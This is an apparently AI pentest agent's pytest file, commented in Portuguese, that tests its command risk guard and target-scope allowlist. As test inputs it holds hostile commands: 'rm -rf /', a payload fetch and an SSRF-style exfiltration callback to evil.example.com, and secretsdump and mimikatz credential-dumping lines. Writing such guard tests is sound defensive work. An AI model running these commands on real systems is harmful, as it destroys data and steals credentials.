"""
Fase 15 / P3.2 - cobertura FOCADA dos modulos de seguranca criticos:
Risk Guard (``pentagent/safety/guard.py``) e Scope Guard
(``pentagent/safety/scope.py``).

Em vez de apenas subir o numero global de --cov-fail-under, este arquivo
exercita exatamente os ramos que ficavam descobertos nesses dois modulos
(extensoes custom de block/caution, kill switch global, aprovacao de comando
BLOQUEADO, propriedades de compatibilidade do Scope, denylist e a normalizacao
de entradas invalidas). Sao os modulos que decidem o que PODE rodar.
"""
from __future__ import annotations

from pentagent.safety.guard import BLOCKED, CAUTION, Guard, GuardDecision
from pentagent.safety.scope import Scope, _HostMatcher


# --------------------------------------------------------------------------- #
# Risk Guard
# --------------------------------------------------------------------------- #
def _guard(entries=("127.0.0.1",), **kw) -> Guard:
    return Guard(Scope(list(entries)), **kw)


def test_guard_comando_vazio_bloqueado():
    assert _guard().evaluate("").verdict == BLOCKED


def test_guard_extra_block_estende_denylist():
    """Ramificacao extra_block do __init__ (padrao custom do operador)."""
    g = _guard(extra_block=[r"\bforbidden-tool\b"])
    d = g.evaluate("forbidden-tool --scan x")
    assert d.verdict == BLOCKED
    assert "forbidden-tool" in d.reason


def test_guard_extra_caution_estende_aprovacao():
    """Ramificacao extra_caution do __init__ (intrusivo custom)."""
    g = _guard(extra_caution=[r"\bmytool\b"])
    d = g.evaluate("mytool --aggressive")
    assert d.verdict == CAUTION


def test_guard_kill_switch_global(tmp_path):
    """Flag global fora do run (PENTAGENT_KILL_FLAG) tambem aciona o switch."""
    run_dir = tmp_path / "run"
    run_dir.mkdir()
    global_flag = tmp_path / "global.kill"
    global_flag.write_text("x", encoding="utf-8")

    # sem flag local, com flag global -> True
    assert Guard.check_kill_switch(run_dir, global_flag) is True
    # sem nenhuma flag -> False
    assert Guard.check_kill_switch(run_dir, None) is False


def test_guard_request_approval_bloqueado_retorna_false():
    """Comando BLOQUEADO nunca e aprovado, mesmo com politica permissiva."""
    dec = GuardDecision(BLOCKED, "destrutivo")
    assert Guard.request_approval("rm -rf /", dec,
                                  {"safe": "auto", "caution": "auto",
                                   "blocked": "never"}) is False


def test_guard_request_approval_auto_caution():
    dec = GuardDecision(CAUTION, "intrusivo")
    assert Guard.request_approval("sqlmap -u x", dec,
                                  {"safe": "auto", "caution": "auto"}) is True


def test_guard_request_approval_never_caution():
    dec = GuardDecision(CAUTION, "intrusivo")
    assert Guard.request_approval("sqlmap -u x", dec,
                                  {"safe": "auto", "caution": "never"}) is False


def test_guard_escopo_bloqueia_antes_da_execucao():
    g = _guard(["10.0.0.1"])
    d = g.evaluate("curl http://example.com/")
    assert d.verdict == BLOCKED
    assert "escopo" in d.reason


# --------------------------------------------------------------------------- #
# Scope Guard - normalizacao de entradas (_HostMatcher)
# --------------------------------------------------------------------------- #
def test_scope_extract_hosts_ignora_nomes_de_script_fase21():
    """secretsdump.py/GetNPUsers.py etc nao sao hosts (bug real - Fase 21)."""
    s = Scope(["127.0.0.1"])
    ok, motivo = s.check_command(
        "secretsdump.py domain/user:pass@127.0.0.1")
    assert ok, motivo
    ok, motivo = s.check_command(
        "GetNPUsers.py domain/ -usersfile users 127.0.0.1")
    assert ok, motivo
    ok, motivo = s.check_command("mimikatz.exe sekurlsa::logonpasswords")
    assert ok, motivo


def test_scope_extract_hosts_ainda_bloqueia_dominio_real_fase21():
    """O filtro de extensao de script nao abre excecao para dominios reais."""
    s = Scope(["127.0.0.1"])
    ok, motivo = s.check_command("curl http://evil.example.com/payload.py")
    assert not ok and "evil.example.com" in motivo


def test_scope_extract_hosts_ignora_destino_git_bare_repo():
    """Achado rodando Cybench de verdade (2026-11-27, alvo
    22-back-to-the-past): `git clone --mirror <url> repo.git` era bloqueado
    porque o destino posicional 'repo.git' (convencao padrao de nome de
    repositorio bare do git) batia em `_DOMAIN_RE` e era tratado como host
    fora de escopo - confirmado no audit.jsonl do run real. A URL do alvo em
    si, dentro do escopo, continua liberada; so o nome de destino tipo
    'algo.git' deixa de ser lido como dominio."""
    s = Scope(["127.0.0.1", "localhost"])
    ok, motivo = s.check_command(
        "git clone --mirror http://localhost:8081/.git repo.git")
    assert ok, motivo


def test_scope_extract_hosts_ainda_bloqueia_git_clone_fora_do_escopo():
    """O filtro de 'repo.git' nao abre excecao para a URL de origem real."""
    s = Scope(["127.0.0.1"])
    ok, motivo = s.check_command(
        "git clone --mirror http://evil.example.com/.git repo.git")
    assert not ok and "evil.example.com" in motivo


def test_scope_http_request_nao_le_user_agent_como_ip():
    """Achado real rodando Cybench de verdade (2026-11-27, alvo LockTalk):
    um User-Agent de navegador real ('...Chrome/124.0.0.0...') tem formato
    X.X.X.X identico a IPv4 e era lido como alvo fora de escopo - confirmado
    no audit.jsonl do run real. O alvo verdadeiro (localhost) continua
    dentro do escopo normalmente."""
    s = Scope(["127.0.0.1", "localhost"])
    cmd = (
        'http_request get http://localhost:1337/api/v1/get_ticket '
        '{"headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; '
        'x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 '
        'Safari/537.36"}, "follow": true}'
    )
    ok, motivo = s.check_command(cmd)
    assert ok, motivo


def test_scope_http_request_ainda_bloqueia_url_alvo_fora_do_escopo():
    """O fix do User-Agent nao abre excecao pra URL alvo real fora do escopo."""
    s = Scope(["127.0.0.1"])
    ok, motivo = s.check_command(
        'http_request get http://evil.example.com/x {"follow": true}')
    assert not ok and "evil.example.com" in motivo


def test_scope_http_request_ainda_bloqueia_url_escondida_no_json():
    """Uma URL explicita (ex: payload tipo SSRF) DENTRO do blob JSON
    continua sendo validada - o fix so ignora IPv4/dominio GENERICO
    (ex: numero de versao em User-Agent), nao URLs literais."""
    s = Scope(["127.0.0.1", "localhost"])
    ok, motivo = s.check_command(
        'http_request get http://localhost:1337/x '
        '{"callback": "http://evil.example.com/steal"}')
    assert not ok and "evil.example.com" in motivo


def test_matcher_ignora_entrada_vazia():
    m = _HostMatcher(["", "   ", None])
    assert bool(m) is False
    assert m.matches("") is False


def test_matcher_extrai_host_de_url():
    m = _HostMatcher(["http://alvo.local/"])
    assert m.matches("alvo.local") is True
    assert m.matches("sub.alvo.local") is True   # subdominio


def test_matcher_cidr_valido_e_invalido():
    ok = _HostMatcher(["192.168.0.0/24"])
    assert ok.matches("192.168.0.55") is True
    # prefixo invalido (>=33) nao pode explodir: cai como dominio e nao casa IP
    bad = _HostMatcher(["1.1.1.1/99"])
    assert bad.matches("1.1.1.1") is False


def test_matcher_bool_e_ip_direto():
    m = _HostMatcher(["10.0.0.1"])
    assert bool(m) is True
    assert m.matches("10.0.0.1") is True
    assert m.matches("10.9.9.9") is False


# --------------------------------------------------------------------------- #
# Scope Guard - API publica (propriedades, denylist, URLs)
# --------------------------------------------------------------------------- #
def test_scope_propriedades_de_compatibilidade():
    s = Scope(["10.0.0.1", "10.0.0.0/30", "alvo.local"])
    assert "10.0.0.1" in s.ips
    assert any(str(n) == "10.0.0.0/30" for n in s.ip_ranges)
    assert "alvo.local" in s.domains


def test_scope_denylist_tem_precedencia():
    s = Scope(["10.0.0.1", "blocked.local"], deny_entries=["blocked.local"])
    assert s.is_denied("blocked.local") is True
    assert s.contains_host("blocked.local") is False   # negado mesmo na allow
    assert s.contains_host("10.0.0.1") is True
    assert "blocked.local" in s.denied_entries


def test_scope_contains_host_vazio():
    s = Scope(["10.0.0.1"])
    assert s.contains_host("") is False


def test_scope_contains_url_valida_e_invalida():
    s = Scope(["alvo.local"])
    assert s.contains_url("http://alvo.local/path") is True
    assert s.contains_url("http://fora.local/") is False
    # URL malformada nao pode levantar excecao -> False
    assert s.contains_url("http://[::1") is False


def test_scope_check_command_url_only_ignora_wordlist():
    s = Scope(["127.0.0.1"])
    ok, _ = s.check_command("gobuster dir -u http://127.0.0.1 -w /usr/share/wordlists/common.txt")
    assert ok is True


def test_scope_check_command_url_sem_host_e_ignorado():
    """URL sem host extraivel nao deve virar falso 'fora do escopo'."""
    s = Scope(["127.0.0.1"])
    ok, _ = s.check_command("dirfuzz http://?x http://127.0.0.1")
    assert ok is True


def test_scope_check_command_denylist():
    s = Scope(["10.0.0.1", "negado.local"], deny_entries=["negado.local"])
    ok, motivo = s.check_command("curl http://negado.local/")
    assert ok is False
    assert "negado" in motivo.lower() or "autorizado" in motivo.lower()


def test_scope_extract_hosts_url_sem_host():
    s = Scope(["127.0.0.1"])
    # nao levanta e nao inclui host vazio
    hosts = s._extract_hosts("http://:80/path http://127.0.0.1/x")
    assert "127.0.0.1" in hosts
    assert "" not in hosts


# --------------------------------------------------------------------------- #
# Scope Guard - caminho LOCAL_FILE_TOOLS de check_command
# --------------------------------------------------------------------------- #
def test_scope_check_command_local_file_tool_url_sem_host_e_host_valido():
    """Primeiro token e ferramenta local (strings/readelf...).

    Deve: (a) ignorar URL sem host extraivel (linha de 'continue') e (b)
    continuar o laco quando o host ESTA no escopo (sem retornar cedo).
    """
    s = Scope(["127.0.0.1"])
    ok, motivo = s.check_command("strings http://?q http://127.0.0.1/bin")
    assert ok is True, motivo


def test_scope_check_command_local_file_tool_denylist():
    """Mesmo em ferramenta local, alvo na denylist precisa ser barrado."""
    s = Scope(["127.0.0.1", "negado.local"], deny_entries=["negado.local"])
    ok, motivo = s.check_command("readelf http://negado.local/x")
    assert ok is False
    assert "negado" in motivo.lower() or "autorizado" in motivo.lower()


def test_scope_check_command_local_file_tool_fora_do_escopo():
    s = Scope(["127.0.0.1"])
    ok, motivo = s.check_command("strings http://fora.local/x")
    assert ok is False
    assert "fora do escopo" in motivo.lower()
